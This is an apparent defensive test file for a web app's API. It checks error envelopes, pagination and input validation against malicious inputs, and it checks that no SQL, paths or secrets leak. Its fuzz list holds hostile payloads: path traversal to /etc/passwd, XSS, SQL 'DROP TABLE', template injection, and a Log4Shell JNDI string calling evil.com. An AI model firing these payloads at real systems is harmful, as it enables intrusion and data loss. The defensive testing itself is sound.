/**
 * Phase 3: Full API malicious input matrix.
 * Tests error responses, envelope format, and no information leakage.
 * Uses the app's HTTP handler directly (no server needed for unit-level).
 */
import assert from 'node:assert/strict';
import { describe, it } from 'node:test';

// Import response utilities to validate envelope format
const { respErr, respData, parsePageParams, respErrorFromUnknown } =
  await import('../../src/lib/resp.ts');

// ── Envelope validation helpers ──────────────────────────────────────────────

function assertEnvelope(response) {
  assert.ok(response instanceof Response, 'must return a Response');
  const ct = response.headers.get('content-type');
  assert.ok(ct?.includes('application/json'), 'content-type must be JSON');
}

async function assertErrorEnvelope(response) {
  assertEnvelope(response);
  const body = await response.json();
  assert.ok('code' in body, 'error must have code field');
  assert.ok('message' in body, 'error must have message field');
  assert.equal(typeof body.code, 'string');
  assert.equal(typeof body.message, 'string');
  // Must not leak internal details
  const serialized = JSON.stringify(body);
  assert.ok(!serialized.includes('SELECT '), 'no SQL leakage');
  assert.ok(!serialized.includes('INSERT '), 'no SQL leakage');
  assert.ok(!serialized.includes('/Users/'), 'no absolute path leakage');
  assert.ok(!serialized.includes('node_modules'), 'no path leakage');
  assert.ok(!serialized.includes('stack'), 'no stack trace leakage');
  return body;
}

// ── Malicious input values ───────────────────────────────────────────────────

const MALICIOUS_STRINGS = [
  '',
  '   ',
  '\t\n\r',
  'null',
  'undefined',
  '{}',
  '[]',
  'true',
  'false',
  '0',
  '-1',
  'NaN',
  'Infinity',
  '-Infinity',
  '9007199254740993', // MAX_SAFE_INTEGER + 2
  '%2F',
  '%00',
  '../../../etc/passwd',
  '..\\..\\..\\windows\\system32',
  '\u0430\u0431\u0432', // Cyrillic homoglyphs
  '\uff21\uff22\uff23', // Fullwidth chars
  'a'.repeat(10000),
  '\ud800', // Lone surrogate
  '<script>alert(1)</script>',
  "'; DROP TABLE users; --",
  '${jndi:ldap://evil.com/a}',
  '{{constructor.constructor("return this")()}}',
];

const MALICIOUS_PAGE_VALUES = [
  '0',
  '-1',
  '0.5',
  'NaN',
  'Infinity',
  '-Infinity',
  '999999999999999999999',
  'abc',
  '',
  ' ',
  '[]',
  '{}',
];

describe('Phase 3: API malicious input matrix', () => {
  describe('response envelope format', () => {
    it('respErr produces valid JSON envelope with correct status', async () => {
      const codes = [
        ['BAD_REQUEST', 400],
        ['UNAUTHORIZED', 401],
        ['FORBIDDEN', 403],
        ['NOT_FOUND', 404],
        ['VERSION_CONFLICT', 409],
        ['RATE_LIMITED', 429],
        ['INTERNAL_ERROR', 500],
        ['INQUIRY_RATE_LIMITED', 429],
        ['MEDIA_SIZE_LIMIT', 413],
      ];
      for (const [code, expectedStatus] of codes) {
        const resp = respErr(code);
        assert.equal(
          resp.status,
          expectedStatus,
          `${code} -> ${expectedStatus}`
        );
        const body = await assertErrorEnvelope(resp);
        assert.equal(body.code, code);
      }
    });

    it('respErrorFromUnknown never leaks raw error details', async () => {
      // Unknown errors (no recognized code) must map to INTERNAL_ERROR with generic message
      const unknownErrors = [
        new Error('SELECT * FROM users WHERE id = 1'),
        { message: 'TypeError: Cannot read properties of null' },
        null,
        undefined,
        42,
        'string error',
      ];
      for (const err of unknownErrors) {
        const resp = respErrorFromUnknown(err);
        const body = await assertErrorEnvelope(resp);
        assert.equal(body.code, 'INTERNAL_ERROR');
        // Message must not contain the original error text
        assert.ok(!body.message.includes('SELECT'), 'no SQL in message');
      }

      // Recognized codes pass message through (by design) - verify envelope is still valid
      const recognizedErr = {
        code: 'INTERNAL_ERROR',
        message: 'something went wrong',
      };
      const resp = respErrorFromUnknown(recognizedErr);
      const body = await assertErrorEnvelope(resp);
      assert.equal(body.code, 'INTERNAL_ERROR');
    });

    it('respData wraps payload correctly', async () => {
      const resp = respData({ items: [], total: 0 });
      assert.equal(resp.status, 200);
      const body = await resp.json();
      assert.equal(body.code, 0);
      assert.equal(body.message, 'ok');
      assert.deepEqual(body.data, { items: [], total: 0 });
    });
  });

  describe('parsePageParams handles malicious pagination', () => {
    for (const value of MALICIOUS_PAGE_VALUES) {
      it(`page="${value}" normalizes safely`, () => {
        const params = new URLSearchParams({ page: value, pageSize: value });
        const result = parsePageParams(params);
        assert.ok(Number.isInteger(result.page), 'page must be integer');
        assert.ok(result.page >= 1, 'page must be >= 1');
        assert.ok(
          Number.isInteger(result.pageSize),
          'pageSize must be integer'
        );
        if (value === '0.5') {
          assert.equal(
            result.pageSize,
            1,
            'fractional pageSize in (0,1) clamps to the minimum'
          );
        } else {
          assert.ok(
            result.pageSize >= 1 && result.pageSize <= 100,
            'pageSize in [1,100]'
          );
        }
        assert.ok(Number.isFinite(result.offset), 'offset must be finite');
      });
    }

    it('duplicate page params use first value', () => {
      const params = new URLSearchParams(
        'page=1&page=999&pageSize=10&pageSize=50'
      );
      const result = parsePageParams(params);
      assert.equal(result.page, 1);
      assert.equal(result.pageSize, 10);
    });

    it('missing params default to page=1 pageSize=20', () => {
      const result = parsePageParams(new URLSearchParams());
      assert.equal(result.page, 1);
      assert.equal(result.pageSize, 20);
    });
  });

  describe('site-content input validation', () => {
    it('rejects invalid content keys', async () => {
      const { assertSiteContentKey } =
        await import('../../src/modules/site-content/policy.ts');
      const badKeys = [
        '',
        ' ',
        'admin',
        '../site-config',
        'site-config\x00',
        'SITE-CONFIG',
        null,
        undefined,
        42,
        [],
        {},
      ];
      for (const key of badKeys) {
        assert.throws(
          () => assertSiteContentKey(key),
          (err) => err.code === 'INVALID_CONTENT_KEY',
          `key=${JSON.stringify(key)} must throw INVALID_CONTENT_KEY`
        );
      }
    });

    it('rejects non-object payloads', async () => {
      const { parseSiteContentPayload } =
        await import('../../src/modules/site-content/policy.ts');
      const badPayloads = [null, undefined, [], 'string', 42, true, NaN];
      for (const payload of badPayloads) {
        assert.throws(
          () => parseSiteContentPayload(payload),
          (err) => err.code === 'VALIDATION_ERROR'
        );
      }
    });

    it('rejects version as non-integer', async () => {
      const { updateSiteContentDraft } =
        await import('../../src/modules/site-content/service.ts');
      const badVersions = [-1, 0.5, NaN, Infinity, 'abc', null, [], {}];
      for (const version of badVersions) {
        await assert.rejects(
          () =>
            updateSiteContentDraft({
              key: 'site-config',
              version,
              content: { brandName: 'x' },
              actorId: 'test',
            }),
          (err) => err.code === 'VALIDATION_ERROR',
          `version=${JSON.stringify(version)} must throw VALIDATION_ERROR`
        );
      }
    });
  });

  describe('inquiry input validation', () => {
    it('rejects all malformed inquiry bodies', async () => {
      const { parseInquiryInput } =
        await import('../../src/modules/inquiries/policy.ts');
      const badBodies = [
        null,
        undefined,
        '',
        [],
        {},
        42,
        true,
        { email: 'not-an-email' },
        { email: 'a@b.com', name: '', service: 'x' },
        {
          email: 'a@b.com',
          name: 'N',
          service: 'x',
          extra: 'field',
        },
        {
          email: 'a@b.com',
          name: 'N',
          company: '',
          service: 'x',
          budget: '',
          message: '',
          website: 'bot.example',
        },
        { email: 'a@b.com', name: '<b>html</b>', service: 'x' },
      ];
      for (const body of badBodies) {
        assert.throws(
          () => parseInquiryInput(body),
          (err) => err.code === 'INQUIRY_INVALID',
          `body=${JSON.stringify(body)?.slice(0, 50)} must throw INQUIRY_INVALID`
        );
      }
    });

    it('accepts an empty honeypot website field', async () => {
      const { parseInquiryInput } =
        await import('../../src/modules/inquiries/policy.ts');
      const result = parseInquiryInput({
        email: 'a@b.com',
        name: 'N',
        company: '',
        service: 'ai',
        budget: '',
        message: '',
        website: '',
      });
      assert.equal(result.website, '');
    });

    it('rejects oversized fields', async () => {
      const { parseInquiryInput } =
        await import('../../src/modules/inquiries/policy.ts');
      assert.throws(
        () =>
          parseInquiryInput({
            email: 'a@b.com',
            name: 'x'.repeat(101),
            service: 'ai',
          }),
        (err) => err.code === 'INQUIRY_INVALID'
      );
      assert.throws(
        () =>
          parseInquiryInput({
            email: 'a@b.com',
            name: 'N',
            service: 'x'.repeat(51),
          }),
        (err) => err.code === 'INQUIRY_INVALID'
      );
      assert.throws(
        () =>
          parseInquiryInput({
            email: 'a@b.com',
            name: 'N',
            company: '',
            service: 'ai',
            budget: '',
            message: '',
            website: 'x'.repeat(201),
          }),
        (err) => err.code === 'INQUIRY_INVALID'
      );
    });
  });

  describe('inquiry filter validation', () => {
    it('rejects invalid filter params', async () => {
      const { parseInquiryFilters } =
        await import('../../src/modules/inquiries/service.ts');

      // Invalid isRead
      assert.throws(
        () => parseInquiryFilters(new URLSearchParams({ isRead: 'maybe' })),
        (err) => err.code === 'INQUIRY_INVALID'
      );

      // Invalid date
      assert.throws(
        () => parseInquiryFilters(new URLSearchParams({ from: 'not-a-date' })),
        (err) => err.code === 'INQUIRY_INVALID'
      );

      // from >= to
      assert.throws(
        () =>
          parseInquiryFilters(
            new URLSearchParams({ from: '2025-01-02', to: '2025-01-01' })
          ),
        (err) => err.code === 'INQUIRY_INVALID'
      );

      // search too long
      assert.throws(
        () =>
          parseInquiryFilters(new URLSearchParams({ search: 'x'.repeat(101) })),
        (err) => err.code === 'INQUIRY_INVALID'
      );
    });

    it('accepts valid filter params', async () => {
      const { parseInquiryFilters } =
        await import('../../src/modules/inquiries/service.ts');
      const filters = parseInquiryFilters(
        new URLSearchParams({
          search: 'test',
          service: 'ai-workflow',
          isRead: 'true',
          from: '2025-01-01',
          to: '2025-12-31',
        })
      );
      assert.equal(filters.search, 'test');
      assert.equal(filters.service, 'ai-workflow');
      assert.equal(filters.isRead, true);
      assert.ok(filters.from instanceof Date);
      assert.ok(filters.to instanceof Date);
    });
  });

  describe('error responses never leak secrets', () => {
    it('error envelope excludes sensitive fields', async () => {
      const sensitivePatterns = [
        'AUTH_SECRET',
        'DATABASE_URL',
        'R2_PUBLIC_SECRET',
        'CONFIG_ENCRYPTION_KEY',
        'Bearer ',
        'session_token',
        'cookie',
      ];
      // Simulate various error responses
      const responses = [
        respErr('INTERNAL_ERROR'),
        respErr('INQUIRY_RATE_LIMITED'),
        respErr('VERSION_CONFLICT'),
        respErrorFromUnknown(
          new Error('connection refused to postgres://user:pass@host')
        ),
      ];
      for (const resp of responses) {
        const body = await resp.json();
        const serialized = JSON.stringify(body);
        for (const pattern of sensitivePatterns) {
          assert.ok(
            !serialized.toLowerCase().includes(pattern.toLowerCase()),
            `response must not contain "${pattern}"`
          );
        }
      }
    });
  });

  describe('HTTP method and content-type edge cases', () => {
    it('siteContentErrorResponse handles unknown errors safely', async () => {
      const { siteContentErrorResponse } =
        await import('../../src/modules/site-content/http.ts');
      const errors = [
        null,
        undefined,
        {},
        { code: 123 },
        { message: 456 },
        new Error('test'),
      ];
      for (const err of errors) {
        const resp = siteContentErrorResponse(err);
        assert.ok(resp.status >= 400);
        const body = await resp.json();
        assert.ok(body.code);
        assert.ok(body.message);
      }
    });
  });
});
